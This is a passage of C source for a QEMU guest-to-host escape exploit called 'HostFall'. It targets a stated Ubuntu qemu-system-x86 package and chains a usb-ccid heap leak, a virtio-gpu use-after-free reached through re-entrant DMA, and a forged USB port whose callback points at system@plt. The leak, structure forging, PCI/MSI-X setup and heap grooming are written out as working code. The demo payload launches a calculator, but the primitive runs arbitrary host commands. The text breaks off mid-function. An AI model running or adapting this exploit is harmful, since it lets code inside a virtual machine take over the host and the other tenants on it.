#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif
#include <stdio.h>
#include <stdint.h>
#include <stdarg.h>
#include <unistd.h>
#include <fcntl.h>
#include <string.h>
#include <errno.h>
#include <sys/mman.h>
#include <sys/io.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <time.h>
#include <stdlib.h>
#include <dirent.h>
#include <sys/ioctl.h>
#include <linux/usbdevice_fs.h>
#include <linux/usb/ch9.h>

// HostFall - QEMU 10.2.1 guest-to-host escape (x86_64, TCG and KVM).
//
// Chains three disclosed QEMU defects into a deterministic host code-execution
// primitive against the stock Ubuntu qemu-system-x86 1:10.2.1+ds-1ubuntu3.2:
//
//   1. usb-ccid pending bulk-in ring reuse (CVE-2026-18204): a 128 KiB
//      out-of-bounds read of host heap resolves the QEMU PIE base, the libglib
//      base, and the USBCCIDState address, defeating ASLR.
//
//   2. Re-entrant ECAM DMA (CVE-2026-144214) combined with the virtio-gpu
//      reset use-after-free (work item #3467): a virtio-gpu MSI-X vector
//      targets a virtio-scsi notify MMIO; a SCSI INQUIRY split scatter-gather
//      list writes the vendor string into the PCIe bridge control register and
//      raises the Secondary Bus Reset bit. virtio_gpu_reset frees an in-flight
//      command without detaching it; the block reset's blk_drain dispatches a
//      pending virtio-scsi request whose descriptor maps the device's own MSI-X
//      table, so the bounce-buffer allocation reclaims the freed GPU command
//      chunk.
//
//   3. The reclaimed chunk is converted into a two-pointer QTAILQ_REMOVE write
//      that overwrites USBDevice.port with a forged USBPort living in
//      bulk_out_data.
//
//   4. USBDEVFS_RESET, SET_FEATURE(DEVICE_REMOTE_WAKEUP) and a CCID
//      GetSlotStatus reach usb_wakeup; the forged port's ops->wakeup resolves
//      to system@plt and the port carries the command string, so the host
//      executes it.
//
// The three underlying defects are fixed in upstream QEMU 11.x. This chain
// targets an LTS package that still ships the vulnerable code.

#define ECAM_BASE 0xb0000000ULL
#define ECAM_PPB0_BC (ECAM_BASE + (1ULL << 20) + 0x3c)

// ---------------- USB CCID (usb-ccid) leak + hijack helpers ----------------
static int usbfd = -1, usb_ep_out = -1, usb_ep_in = -1;
static uint64_t g_slot7 = 0, g_B = 0, g_bulk_out = 0, g_Vport = 0, g_Vops = 0, g_Ytarget = 0, g_glib = 0, g_pie = 0, g_system_plt = 0;

static int usb_get_desc(int f, uint8_t dt, uint8_t idx, void *buf, uint16_t len)
{
    struct usbdevfs_ctrltransfer ct;

    memset(&ct, 0, sizeof ct);
    ct.bRequestType = 0x80;
    ct.bRequest = USB_REQ_GET_DESCRIPTOR;
    ct.wValue = (dt << 8) | idx;
    ct.wIndex = 0;
    ct.wLength = len;
    ct.timeout = 1000;
    ct.data = buf;
    return ioctl(f, USBDEVFS_CONTROL, &ct);
}

static int usb_bulk_out(int f, int ep, const void *data, unsigned len)
{
    struct usbdevfs_bulktransfer bt;

    memset(&bt, 0, sizeof bt);
    bt.ep = ep;
    bt.len = len;
    bt.timeout = 5000;
    bt.data = (void *)data;
    return ioctl(f, USBDEVFS_BULK, &bt);
}

static int usb_bulk_in(int f, int ep, void *data, unsigned len)
{
    struct usbdevfs_bulktransfer bt;

    memset(&bt, 0, sizeof bt);
    bt.ep = ep;
    bt.len = len;
    bt.timeout = 5000;
    bt.data = data;
    return ioctl(f, USBDEVFS_BULK, &bt);
}

static int find_ccid(char *path, size_t plen)
{
    for (int bus = 1; bus <= 8; bus++) {
        char dir[64];

        snprintf(dir, sizeof dir, "/dev/bus/usb/%03d", bus);
        DIR *d = opendir(dir);
        if (!d) {
            continue;
        }

        struct dirent *e;
        while ((e = readdir(d))) {
            if (e->d_name[0] < '0' || e->d_name[0] > '9') {
                continue;
            }

            char p[128];
            snprintf(p, sizeof p, "%.60s/%.40s", dir, e->d_name);

            int f = open(p, O_RDWR);
            if (f < 0) {
                continue;
            }

            struct usb_device_descriptor dd;
            memset(&dd, 0, sizeof dd);
            int r = usb_get_desc(f, USB_DT_DEVICE, 0, &dd, sizeof dd);
            if (r >= 8 && dd.idVendor == 0x08e6 && dd.idProduct == 0x4433) {
                closedir(d);
                snprintf(path, plen, "%s", p);
                return f;
            }

            close(f);
        }

        closedir(d);
    }
    return -1;
}

static int usb_parse_eps(int f)
{
    uint8_t *cfg = (uint8_t *)calloc(1, 512);
    if (!cfg) {
        return -1;
    }

    usb_get_desc(f, USB_DT_CONFIG, 0, cfg, 512);
    int off = cfg[0];
    int tot = cfg[2] | (cfg[3] << 8);
    usb_ep_in = -1;
    usb_ep_out = -1;

    while (off + 2 <= tot) {
        int bl = cfg[off];
        int bt = cfg[off + 1];

        if (bt == USB_DT_ENDPOINT && bl >= 7) {
            uint8_t ep = cfg[off + 2];
            uint8_t attr = cfg[off + 3];
            if ((attr & 3) == 2) {
                if (ep & 0x80) {
                    usb_ep_in = ep;
                } else {
                    usb_ep_out = ep;
                }
            }
        }

        if (bl <= 0) {
            break;
        }
        off += bl;
    }

    free(cfg);
    return (usb_ep_in > 0 && usb_ep_out > 0) ? 0 : -1;
}

static uint32_t usb_seq = 0;

static int ccid_send_type(int f, int ep, uint8_t type)
{
    uint8_t m[10];

    memset(m, 0, sizeof m);
    m[0] = type;
    m[6] = (uint8_t)(usb_seq++);
    return usb_bulk_out(f, ep, m, 10);
}

struct vring_desc {
    uint64_t addr;
    uint32_t len;
    uint16_t flags;
    uint16_t next;
} __attribute__((packed));

struct vring_avail {
    volatile uint16_t flags;
    volatile uint16_t idx;
    volatile uint16_t ring[64];
} __attribute__((packed));

struct vring_used16 {
    volatile uint16_t flags;
    volatile uint16_t idx;
} __attribute__((packed));

struct VDev {
    int bus;
    int dev;
    uint64_t bar_phys;
    volatile uint8_t *bar;
    uint32_t notify_off;
    uint64_t notify_phys;
};

enum {
    PG_GDESC, PG_GAVAIL, PG_GUSED, PG_GCMD, PG_GRESP,
    PG_BDESC, PG_BAVAIL, PG_BUSED, PG_BREQ, PG_BDATA, PG_BSTATUS,
    PG_CDESC, PG_CAVAIL, PG_CUSED, PG_CTURREQ, PG_CTURRESP, PG_CR1REQ, PG_CR1RESP, PG_CSCRATCH,
    PG_DDESC, PG_DAVAIL, PG_DUSED, PG_DTURREQ0, PG_DTURRESP0, PG_DTURREQ1, PG_DTURRESP1,
    PG_DGREQ, PG_DGRESP, PG_DGDATA, PG_DRDREQ, PG_DRDRESP, PG_DRDDATA,
    PG_COUNT
};

static const char *pgname[PG_COUNT] = {
    "GDESC", "GAVAIL", "GUSED", "GCMD", "GRESP",
    "BDESC", "BAVAIL", "BUSED", "BREQ", "BDATA", "BSTATUS",
    "CDESC", "CAVAIL", "CUSED", "CTURREQ", "CTURRESP", "CR1REQ", "CR1RESP", "CSCRATCH",
    "DDESC", "DAVAIL", "DUSED", "DTURREQ0", "DTURRESP0", "DTURREQ1", "DTURRESP1",
    "DGREQ", "DGRESP", "DGDATA", "DRDREQ", "DRDRESP", "DRDDATA"
};

static void *pg[PG_COUNT];
static uint64_t pa[PG_COUNT];

static int devmem = -1;
static struct VDev gpu, blk, sc, sd;
static volatile uint8_t *gpu_bar1;
static int g_expcap = -1;

// Output modes:
//   /exploit       full technical detail (vendor / researcher demo)
//   /exploit uwu   community-safe output: every detailed line is suppressed;
//                  only generic researcher-style stages and a redacted ASLR
//                  leak summary are printed.
static int g_uwu = 0;

static void kmsg(const char *s)
{
    if (g_uwu) {
        return;
    }
    ssize_t r = write(1, s, strlen(s));
    (void)r;
}

static void kprintf(const char *fmt, ...)
{
    if (g_uwu) {
        return;
    }
    char b[512];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(b, sizeof b, fmt, ap);
    va_end(ap);
    if (n > 0) {
        ssize_t r = write(1, b, n);
        (void)r;
    }
}

static void rmsg(const char *s)
{
    ssize_t r = write(1, s, strlen(s));
    (void)r;
}

static void rprintf(const char *fmt, ...)
{
    char b[512];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(b, sizeof b, fmt, ap);
    va_end(ap);
    if (n > 0) {
        ssize_t r = write(1, b, n);
        (void)r;
    }
}

static void die(const char *what)
{
    if (g_uwu) {
        rmsg("[!] exploit aborted\n");
    } else {
        kmsg(what);
    }
    exit(1);
}

static void *map_phys(uint64_t p, size_t len)
{
    void *q = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_SHARED, devmem, p);
    if (q == MAP_FAILED) {
        kprintf("MAPFAIL %llx errno=%d\n", (unsigned long long)p, errno);
        return NULL;
    }
    return q;
}

static void *alloc_page(void)
{
    void *p = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) {
        kprintf("ALLOCFAIL errno=%d\n", errno);
        return NULL;
    }
    memset(p, 0, 4096);
    mlock(p, 4096);
    return p;
}

static uint64_t pa_of(void *p)
{
    int fd = open("/proc/self/pagemap", O_RDONLY);
    if (fd < 0) {
        kprintf("PM_OPEN_FAIL %d\n", errno);
        return 0;
    }

    uint64_t e = 0;
    off_t off = ((uintptr_t)p / 4096) * 8;
    ssize_t r = pread(fd, &e, 8, off);
    close(fd);

    if (r != 8 || !(e & (1ULL << 63))) {
        kprintf("PM_FAIL r=%zd e=%llx\n", r, (unsigned long long)e);
        return 0;
    }
    return ((e & ((1ULL << 55) - 1)) << 12) | ((uintptr_t)p & 0xfff);
}

static uint32_t cfg_addr(int b, int d, int f, int o)
{
    return 0x80000000u | (b << 16) | (d << 11) | (f << 8) | (o & 0xfc);
}

static uint8_t cfgr8(int b, int d, int f, int o)
{
    outl(cfg_addr(b, d, f, o), 0xcf8);
    return inb(0xcfc + (o & 3));
}

static uint16_t cfgr16(int b, int d, int f, int o)
{
    outl(cfg_addr(b, d, f, o), 0xcf8);
    return inw(0xcfc + (o & 2));
}

static uint32_t cfgr32(int b, int d, int f, int o)
{
    outl(cfg_addr(b, d, f, o), 0xcf8);
    return inl(0xcfc);
}

static void cfgw8(int b, int d, int f, int o, uint8_t v)
{
    outl(cfg_addr(b, d, f, o), 0xcf8);
    outb(v, 0xcfc + (o & 3));
}

static void cfgw16(int b, int d, int f, int o, uint16_t v)
{
    outl(cfg_addr(b, d, f, o), 0xcf8);
    outw(v, 0xcfc + (o & 2));
}

static void cfgw32(int b, int d, int f, int o, uint32_t v)
{
    outl(cfg_addr(b, d, f, o), 0xcf8);
    outl(v, 0xcfc);
}

static inline void mmio_wr32(struct VDev *v, uint32_t off, uint32_t val)
{
    *(volatile uint32_t *)(v->bar + off) = val;
    __sync_synchronize();
}

static inline uint32_t mmio_rd32(struct VDev *v, uint32_t off)
{
    uint32_t x = *(volatile uint32_t *)(v->bar + off);
    __sync_synchronize();
    return x;
}

static inline void mmio_wr16(struct VDev *v, uint32_t off, uint16_t val)
{
    *(volatile uint16_t *)(v->bar + off) = val;
    __sync_synchronize();
}

static inline uint16_t mmio_rd16(struct VDev *v, uint32_t off)
{
    uint16_t x = *(volatile uint16_t *)(v->bar + off);
    __sync_synchronize();
    return x;
}

static inline void mmio_wr8(struct VDev *v, uint32_t off, uint8_t val)
{
    *(volatile uint8_t *)(v->bar + off) = val;
    __sync_synchronize();
}

static inline void notify_dev(struct VDev *v)
{
    mmio_wr32(v, v->notify_off, 0);
}

static struct vring_desc *descs(int id)
{
    return (struct vring_desc *)pg[id];
}

static struct vring_avail *availq(int id)
{
    return (struct vring_avail *)pg[id];
}

static volatile uint16_t *used_idx_ptr(int id)
{
    return &((struct vring_used16 *)pg[id])->idx;
}

static int wait_used(int id, uint16_t want, int ms)
{
    for (int i = 0; i < ms; i++) {
        if (*used_idx_ptr(id) == want) {
            return 1;
        }
        usleep(1000);
    }
    return 0;
}

static void make_sreq(int pgid, uint8_t *cdb, int cdb_len, uint64_t tag, int lun)
{
    uint8_t *p = (uint8_t *)pg[pgid];

    memset(p, 0, 19 + cdb_len);
    p[0] = 1;
    p[2] = (lun >> 8) & 0x3f;
    p[3] = lun & 0xff;
    memcpy(p + 8, &tag, 8);
    memcpy(p + 19, cdb, cdb_len);
}

static void set_desc(int pgid, int i, uint64_t addr, uint32_t len, uint16_t flags, uint16_t next)
{
    struct vring_desc *d = descs(pgid);

    d[i].addr = addr;
    d[i].len = len;
    d[i].flags = flags;
    d[i].next = next;
}

static void __attribute__((unused)) set_used_status(int pgid, int usedid)
{
    kprintf("  %s used=%u\n", pgname[usedid], (unsigned)*used_idx_ptr(usedid));
}

static void init_virtio(struct VDev *v, int bus, int dev, uint64_t bar_phys, int qidx, int qsize,
                        int descid, int availid, int usedid, int cdb_size, int msix_vec)
{
    v->bus = bus;
    v->dev = dev;
    v->bar_phys = bar_phys;

    cfgw32(bus, dev, 0, 0x20, (uint32_t)bar_phys);
    cfgw32(bus, dev, 0, 0x24, (uint32_t)(bar_phys >> 32));
    cfgw16(bus, dev, 0, 0x04, 6);

    v->bar = (volatile uint8_t *)map_phys(bar_phys, 0x10000);
    if (!v->bar) {
        kprintf("BAR_MAP_FAIL dev=%d:%d\n", bus, dev);
    }

    mmio_wr32(v, 0x00, 0);
    mmio_wr32(v, 0x08, 0);
    mmio_wr32(v, 0x0c, 0);
    mmio_wr32(v, 0x08, 1);
    mmio_wr32(v, 0x0c, 1);

    uint8_t sts[4] = {0, 1, 3, 0x0b};
    for (int i = 0; i < 4; i++) {
        mmio_wr8(v, 0x14, sts[i]);
    }

    if (cdb_size >= 0) {
        mmio_wr32(v, 0x2000 + 20, 96);
        mmio_wr32(v, 0x2000 + 24, (uint32_t)cdb_size);
    }

    mmio_wr16(v, 0x16, (uint16_t)qidx);
    mmio_wr16(v, 0x18, (uint16_t)qsize);
    mmio_wr32(v, 0x20, (uint32_t)pa[descid]);
    mmio_wr32(v, 0x24, (uint32_t)(pa[descid] >> 32));
    mmio_wr32(v, 0x28, (uint32_t)pa[availid]);
    mmio_wr32(v, 0x2c, (uint32_t)(pa[availid] >> 32));
    mmio_wr32(v, 0x30, (uint32_t)pa[usedid]);
    mmio_wr32(v, 0x34, (uint32_t)(pa[usedid] >> 32));

    uint16_t noff = mmio_rd16(v, 0x1e);
    mmio_wr16(v, 0x1c, 1);
    if (msix_vec >= 0) {
        mmio_wr16(v, 0x1a, (uint16_t)msix_vec);
    }
    mmio_wr8(v, 0x14, 0x0f);

    v->notify_off = 0x3000u + (uint32_t)noff * 4;
    v->notify_phys = bar_phys + v->notify_off;
}

int main(int argc, char **argv)
{
    if (argc > 1 && (strcmp(argv[1], "uwu") == 0 || strcmp(argv[1], "UWU") == 0 || strcmp(argv[1], "--uwu") == 0)) {
        g_uwu = 1;
    }

    rmsg("==============================================================\n");
    rmsg(" [*] stock QEMU guest-to-host escape\n");
    rmsg("==============================================================\n");
    rmsg("[*] stage 1/5: host address leak\n");

    mkdir("/proc", 0755);
    mkdir("/dev", 0755);
    mkdir("/sys", 0755);
    mount("proc", "/proc", "proc", 0, NULL);
    mount("sysfs", "/sys", "sysfs", 0, NULL);
    mount("devtmpfs", "/dev", "devtmpfs", 0, NULL);

    kmsg("STAGE1_GUEST_START\n");

    if (iopl(3) != 0) {
        die("IOPL_FAIL\n");
    }

    devmem = open("/dev/mem", O_RDWR | O_SYNC);
    if (devmem < 0) {
        die("DEVMEM_FAIL\n");
    }

    kmsg("E2E_STAGE1_CCID_LEAK\n");

    // ---------------- Phase 1: usb-ccid OOB leak (CVE-2026-18204) ----------------
    {
        char node[128];
        usbfd = -1;

        for (int i = 0; i < 50 && usbfd < 0; i++) {
            usbfd = find_ccid(node, sizeof node);
            if (usbfd < 0) {
                usleep(100000);
            }
        }
        if (usbfd < 0) {
            die("NO_CCID\n");
        }
        kprintf("CCID_NODE %s\n", node);

        if (usb_parse_eps(usbfd) < 0) {
            die("NO_EPS\n");
        }
        kprintf("EP_OUT=%02x EP_IN=%02x\n", usb_ep_out, usb_ep_in);

        // fill 8 slots with 17-byte GetParameters replies
        for (int i = 0; i < 8; i++) {
            ccid_send_type(usbfd, usb_ep_out, 0x6c);
        }

        uint8_t tmp[64];
        for (int i = 0; i < 7; i++) {
            int r = usb_bulk_in(usbfd, usb_ep_in, tmp, 17);
            if (r != 17) {
                kprintf("c%d r=%d\n", i, r);
            }
        }
        {
            int r = usb_bulk_in(usbfd, usb_ep_in, tmp, 16);
            kprintf("partial r=%d\n", r);
        }

        // 8 more reserves wrap the ring and overwrite slot7 (len 10) while current_bulk_in=slot7,pos=16
        for (int i = 0; i < 8; i++) {
            ccid_send_type(usbfd, usb_ep_out, 0x65);
        }

        int LEN = 131072;
        uint8_t *big = (uint8_t *)calloc(1, LEN + 4096);
        if (!big) {
            die("BIG_ALLOC_FAIL\n");
        }
        memset(big, 0xCC, LEN);

        int r = usb_bulk_in(usbfd, usb_ep_in, big, LEN);
        kprintf("BIG_READ r=%d errno=%d\n", r, errno);
        if (r < 1024) {
            die("LEAK_FAIL\n");
        }

        g_slot7 = *(uint64_t *)(big + 392);
        int hoff = -1;
        for (int i = 0; i + 56 <= r; i += 8) {
            uint64_t v = *(uint64_t *)(big + i);
            uint64_t w = *(uint64_t *)(big + i + 8);
            uint64_t u = *(uint64_t *)(big + i + 40);
            if ((v & 0xfff) == 0x550 && w == v + 0x120 && (u & 0xfff) == 0x2a0) {
                g_glib = v - 0x4a550;
                g_pie = u - 0x9dd2a0;
                hoff = i;
                break;
            }
        }
        kprintf("LEAK slot7=%llx hoff=%d glib=%llx pie=%llx\n",
                (unsigned long long)g_slot7, hoff, (unsigned long long)g_glib, (unsigned long long)g_pie);

        if (!g_pie || (g_pie & 0xfff)) {
            die("SCAN_FAIL\n");
        }

        g_B = g_slot7 - 8744ULL;              // USBCCIDState base (bulk_in_pending at 6000, slot7 at +2744)
        g_bulk_out = g_B + 9160ULL;           // bulk_out_data
        g_Vport = g_bulk_out + 0x1000ULL;     // fake USBPort inside bulk_out_data
        g_Vops = g_bulk_out + 0x2000ULL;      // fake USBPortOps
        g_Ytarget = g_B + 152ULL;             // &USBDevice.port (USBDevice at offset 0)
        g_system_plt = g_pie + 0x4c0a80ULL;   // system@plt in stock qemu-system-x86_64
        kprintf("ADDR B=%llx Vport=%llx Vops=%llx Y=%llx sysplt=%llx\n",
                (unsigned long long)g_B, (unsigned long long)g_Vport, (unsigned long long)g_Vops,
                (unsigned long long)g_Ytarget, (unsigned long long)g_system_plt);

        rmsg("[+] ASLR leak: host heap/PIE/libglib bases recovered\n");
        if (!g_uwu) {
            rprintf("    heap_slot7=0x%llx heap_B=0x%llx\n",
                    (unsigned long long)g_slot7, (unsigned long long)g_B);
            rprintf("    PIE_base=0x%llx libglib_base=0x%llx system@plt=0x%llx\n",
                    (unsigned long long)g_pie, (unsigned long long)g_glib, (unsigned long long)g_system_plt);
        }
        rmsg("[+] ASLR bypassed\n");

        // install fake USBPort + fake USBPortOps in bulk_out_data via one 64KB CCID bulk-out
        uint8_t *bo = (uint8_t *)calloc(1, 65536);
        if (!bo) {
            die("BO_ALLOC_FAIL\n");
        }
        bo[0] = 0x65; // GetSlotStatus: reserve fails (ring full) -> no wakeup, bulk_out_pos reset

        uint32_t dl = 65536 - 10;
        memcpy(bo + 1, &dl, 4);

        uint32_t rnd = 0;
        if (syscall(SYS_getrandom, &rnd, sizeof rnd, 0) != (ssize_t)sizeof rnd) {
            rnd = (uint32_t)time(NULL) * 2654435761u;
        }
        uint32_t nonce = rnd & 0xffffffu;

        char cmdline[64];
        int clen = snprintf(cmdline, sizeof cmdline, "gnome-calculator&echo %06x>p", nonce);
        kprintf("NONCE %06x CMD [%s] len=%d\n", nonce, cmdline, clen);
        if (clen <= 0 || clen > 31) {
            die("CMD_TOO_LONG\n");
        }

        memcpy((char *)(bo + 0x1000), cmdline, (size_t)clen);
        *(uint64_t *)(bo + 0x1000 + 32) = g_Vops;
        *(uint64_t *)(bo + 0x2000 + 24) = g_system_plt; // USBPortOps.wakeup

        int wr = usb_bulk_out(usbfd, usb_ep_out, bo, 65536);
        kprintf("FAKE_BO wr=%d errno=%d\n", wr, errno);

        free(bo);
        free(big);
    }

    kmsg("E2E_STAGE2_FAKE_PORT_READY\n");
    rmsg("[*] stage 2/5: preparing host memory corruption primitives\n");

    // pages
    for (int i = 0; i < PG_COUNT; i++) {
        pg[i] = alloc_page();
        pa[i] = pg[i] ? pa_of(pg[i]) : 0;
        if (!pg[i] || !pa[i]) {
            die("PAGE_FAIL\n");
        }
    }

    // MCH ECAM
    cfgw32(0, 0, 0, 0x60, 0xb0000001u);
    cfgw32(0, 0, 0, 0x64, 0);

    // rp0 0->1 sub2; pref e0000000-e00fffff; nonpref e0100000-e01fffff
    cfgw8(0, 1, 0, 0x18, 0);
    cfgw8(0, 1, 0, 0x19, 1);
    cfgw8(0, 1, 0, 0x1a, 2);
    cfgw16(0, 1, 0, 0x20, 0xe010);
    cfgw16(0, 1, 0, 0x22, 0xe010);
    cfgw16(0, 1, 0, 0x24, 0xe001);
    cfgw16(0, 1, 0, 0x26, 0xe001);
    cfgw32(0, 1, 0, 0x28, 0);
    cfgw32(0, 1, 0, 0x2c, 0);
    cfgw16(0, 1, 0, 0x04, 6);

    // ppb0 bus1 dev0: 1->2 sub2; same windows
    cfgw8(1, 0, 0, 0x18, 1);
    cfgw8(1, 0, 0, 0x19, 2);
    cfgw8(1, 0, 0, 0x1a, 2);
    cfgw16(1, 0, 0, 0x20, 0xe010);
    cfgw16(1, 0, 0, 0x22, 0xe010);
    cfgw16(1, 0, 0, 0x24, 0xe001);
    cfgw16(1, 0, 0, 0x26, 0xe001);
    cfgw32(1, 0, 0, 0x28, 0);
    cfgw32(1, 0, 0, 0x2c, 0);
    cfgw16(1, 0, 0, 0x04, 6);

    // rp1 0->3 sub3 pref d0000000-d00fffff
    cfgw8(0, 2, 0, 0x18, 0);
    cfgw8(0, 2, 0, 0x19, 3);
    cfgw8(0, 2, 0, 0x1a, 3);
    cfgw16(0, 2, 0, 0x24, 0xd001);
    cfgw16(0, 2, 0, 0x26, 0xd001);
    cfgw16(0, 2, 0, 0x20, 0xd010);
    cfgw16(0, 2, 0, 0x22, 0xd010); // rp1 non-pref window
    cfgw32(0, 2, 0, 0x28, 0);
    cfgw32(0, 2, 0, 0x2c, 0);
    cfgw16(0, 2, 0, 0x04, 6);

    // rp2 0->4 sub4 pref c0000000-c00fffff; nonpref c0100000-c01fffff (D msix BAR1)
    cfgw8(0, 3, 0, 0x18, 0);
    cfgw8(0, 3, 0, 0x19, 4);
    cfgw8(0, 3, 0, 0x1a, 4);
    cfgw16(0, 3, 0, 0x24, 0xc001);
    cfgw16(0, 3, 0, 0x26, 0xc001);
    cfgw16(0, 3, 0, 0x20, 0xc010);
    cfgw16(0, 3, 0, 0x22, 0xc010);
    cfgw32(0, 3, 0, 0x28, 0);
    cfgw32(0, 3, 0, 0x2c, 0);
    cfgw16(0, 3, 0, 0x04, 6);

    kprintf("IDS gpu=%08x blk=%08x C=%08x D=%08x\n",
            cfgr32(2, 1, 0, 0), cfgr32(2, 2, 0, 0), cfgr32(3, 0, 0, 0), cfgr32(4, 0, 0, 0));

    // GPU BARs + msix cap
    cfgw32(2, 1, 0, 0x20, 0xe0000000u);
    cfgw32(2, 1, 0, 0x24, 0);
    int cap = cfgr8(2, 1, 0, 0x34) & 0xfc;
    for (int i = 0; i < 30 && cap >= 0x40 && cap <= 0xfc; i++) {
        uint8_t cid = cfgr8(2, 1, 0, cap);
        if (cid == 0x11) {
            g_expcap = cap;
            break;
        }
        cap = cfgr8(2, 1, 0, cap + 1) & 0xfc;
    }
    if (g_expcap < 0) {
        die("NO_MSIX\n");
    }

    uint16_t msgctl = cfgr16(2, 1, 0, g_expcap + 2);
    uint32_t tinfo = cfgr32(2, 1, 0, g_expcap + 4);
    int bir = tinfo & 7;
    uint32_t table_off = tinfo & ~7u;
    cfgw32(2, 1, 0, 0x10 + 4 * bir, 0xe0100000u);
    cfgw32(2, 1, 0, 0x10 + 4 * bir + 4, 0);
    cfgw16(2, 1, 0, 0x04, 6);

    gpu_bar1 = (volatile uint8_t *)map_phys(0xe0100000ULL, 0x1000);
    if (!gpu_bar1) {
        die("MSIX_MAP_FAIL\n");
    }

    // init C,D,BLK
    init_virtio(&sc, 3, 0, 0xd0000000ULL, 2, 16, PG_CDESC, PG_CAVAIL, PG_CUSED, 10, -1);
    init_virtio(&sd, 4, 0, 0xc0000000ULL, 2, 64, PG_DDESC, PG_DAVAIL, PG_DUSED, 10, -1);

    // D has vectors=64 -> exclusive MSI-X BAR1 (table 1024B). Map BAR1 at 0xc0100000 and fill entry4 = X=Vport, Y=&dev.port
    cfgw32(4, 0, 0, 0x14, 0xc0100000u);
    {
        volatile uint8_t *dm = (volatile uint8_t *)map_phys(0xc0100000ULL, 0x1000);
        if (dm) {
            volatile uint32_t *e4 = (volatile uint32_t *)(dm + 64);
            e4[0] = (uint32_t)g_Vport;
            e4[1] = (uint32_t)(g_Vport >> 32);
            e4[2] = (uint32_t)g_Ytarget;
            e4[3] = (uint32_t)(g_Ytarget >> 32);
            __sync_synchronize();

            uint32_t chk0 = e4[0], chk1 = e4[1], chk2 = e4[2], chk3 = e4[3];
            kprintf("D_MSIX_E4 %08x %08x %08x %08x\n", chk0, chk1, chk2, chk3);
        } else {
            die("D_MSIX_MAP_FAIL\n");
        }
    }

    init_virtio(&blk, 2, 2, 0xe0040000ULL, 0, 8, PG_BDESC, PG_BAVAIL, PG_BUSED, -1, -1);
    kprintf("NOTIFY C=%llx D=%llx BLK=%llx\n",
            (unsigned long long)sc.notify_phys, (unsigned long long)sd.notify_phys, (unsigned long long)blk.notify_phys);

    // MSI-X entry0 -> C notify MMIO (64-bit addr, data 0, vector ctrl 0)
    {
        volatile uint32_t *e = (volatile uint32_t *)(gpu_bar1 + table_off);
        uint64_t addr = sc.notify_phys;
        e[0] = (uint32_t)addr;
        e[1] = (uint32_t)(addr >> 32);
        e[2] = 0;
        e[3] = 0;
        __sync_synchronize();
        cfgw16(2, 1, 0, g_expcap + 2, (msgctl & 0x7ffu) | 0x8000u);
    }

    init_virtio(&gpu, 2, 1, 0xe0000000ULL, 0, 16, PG_GDESC, PG_GAVAIL, PG_GUSED, -1, 0);
    kprintf("NOTIFY GPU=%llx msix_on=%04x C_cdb=%u D_cdb=%u\n",
            (unsigned long long)gpu.notify_phys, cfgr16(2, 1, 0, g_expcap + 2),
            mmio_rd32(&sc, 0x2000 + 24), mmio_rd32(&sd, 0x2000 + 24));

    // C TUR
    uint8_t cdb[32];
    memset(cdb, 0, sizeof cdb);
    make_sreq(PG_CTURREQ, cdb, 10, 0x1111111111111111ULL, 0);
    set_desc(PG_CDESC, 0, pa[PG_CTURREQ], 29, 1, 1);
    set_desc(PG_CDESC, 1, pa[PG_CTURRESP], 108, 2, 0);

    availq(PG_CAVAIL)->flags = 0;
    availq(PG_CAVAIL)->idx = 1;
    availq(PG_CAVAIL)->ring[0] = 0;
    __sync_synchronize();
    notify_dev(&sc);
    usleep(50000);
    kprintf("C_TUR used=%u status=%u resp=%u\n",
            (unsigned)*used_idx_ptr(PG_CUSED), ((uint8_t *)pg[PG_CTURRESP])[10], ((uint8_t *)pg[PG_CTURRESP])[11]);

    // D TUR lun0 and lun1
    for (int ti = 0; ti < 2; ti++) {
        memset(cdb, 0, 10);
        int rid = ti ? PG_DTURREQ1 : PG_DTURREQ0;
        int pid = ti ? PG_DTURRESP1 : PG_DTURRESP0;

        make_sreq(rid, cdb, 10, 0x3333333333333333ULL + ti, ti);
        set_desc(PG_DDESC, 2 * ti, pa[rid], 29, 1, 2 * ti + 1);
        set_desc(PG_DDESC, 2 * ti + 1, pa[pid], 108, 2, 0);

        availq(PG_DAVAIL)->ring[ti] = 2 * ti;
        __sync_synchronize();
        availq(PG_DAVAIL)->idx = ti + 1;
        __sync_synchronize();
        notify_dev(&sd);

        int ok = wait_used(PG_DUSED, ti + 1, 2000);
        kprintf("D_TUR%d ok=%d used=%u status=%u resp=%u\n",
                ti, ok, (unsigned)*used_idx_ptr(PG_DUSED), ((uint8_t *)pg[pid])[10], ((uint8_t *)pg[pid])[11]);
    }

    // Groom: 8 READ(10) lun1 (60s latency) + sentinel TUR lun0
    uint8_t r10[10];
    memset(r10, 0, 10);
    r10[0] = 0x28;
    r10[7] = 0;
    r10[8] = 1;
    for (int gi = 0; gi < 8; gi++) {
        uint8_t *req = (uint8_t *)pg[PG_DGREQ] + gi * 64;
        uint8_t *p = req;

        memset(p, 0, 29);
        p[0] = 1;
        p[3] = 1;
        uint64_t tag = 0x6666666600000000ULL + gi;
        memcpy(p + 8, &tag, 8);
        memcpy(p + 19, r10, 10);

        int b = gi * 3;
        set_desc(PG_DDESC, b, pa[PG_DGREQ] + gi * 64, 29, 1, b + 1);
        set_desc(PG_DDESC, b + 1, pa[PG_DGRESP] + gi * 256, 108, 3, b + 2);
        set_desc(PG_DDESC, b + 2, pa[PG_DGDATA] + gi * 512, 512, 2, 0);
    }

    // sentinel TUR at desc 24/25, reuse DTURREQ0/DTURRESP0 pages
    memset(cdb, 0, 10);
    make_sreq(PG_DTURREQ0, cdb, 10, 0x7777777777777777ULL, 0);
    set_desc(PG_DDESC, 24, pa[PG_DTURREQ0], 29, 1, 25);
    set_desc(PG_DDESC, 25, pa[PG_DTURRESP0], 108, 2, 0);
    {
        uint16_t heads[9] = {0, 3, 6, 9, 12, 15, 18, 21, 24};
        for (int hi = 0; hi < 9; hi++) {
            availq(PG_DAVAIL)->ring[2 + hi] = heads[hi];
        }
        __sync_synchronize();
        availq(PG_DAVAIL)->idx = 11;
        __sync_synchronize();
    }
    notify_dev(&sd);
    int gok = wait_used(PG_DUSED, 3, 3000);
    kprintf("D_GROOM ok=%d used=%u\n", gok, (unsigned)*used_idx_ptr(PG_DUSED));

